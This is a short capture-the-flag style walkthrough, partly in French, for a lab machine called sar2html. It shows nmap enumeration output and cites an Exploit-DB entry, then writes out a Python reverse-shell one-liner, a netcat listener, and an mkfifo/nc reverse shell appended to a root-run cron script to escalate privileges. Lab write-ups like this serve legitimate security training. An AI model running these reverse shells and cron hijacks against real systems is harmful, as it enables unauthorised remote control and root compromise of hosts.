# sar2html
**Enumeration**
sudo nmap -sS  -Pn 192.168.182.35                
Starting Nmap 7.92 ( https://nmap.org ) at 2023-04-02 10:54 CEST
Nmap scan report for 192.168.182.35
Host is up (0.029s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Starting Nmap 7.92 ( https://nmap.org ) at 2023-04-02 10:56 CEST
Pre-scan script results:
|_broadcast-avahi-dos: ERROR: Script execution failed (use -d to debug)
Nmap scan report for 192.168.182.35
Host is up (0.028s latency).

PORT   STATE SERVICE
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum: 
|   /robots.txt: Robots file
|_  /phpinfo.php: Possible information file
|_http-csrf: Couldn't find any CSRF vulnerabilities

Robots.txt
http://192.168.182.35/sar2HTML

**Exploit** 
https://www.exploit-db.com/exploits/49344
python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'
nc -lvnp 4444
Elevation de Privilège
cron tab
Excécution d'un cron tab avec root
Write.sh
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.11.0.4 1234 >/tmp/f" >> write.sh

obtenir un shell
 python3 -c "import pty; pty.spawn('/bin/bash')"
cat /root/proof.txt

#Amaterasu






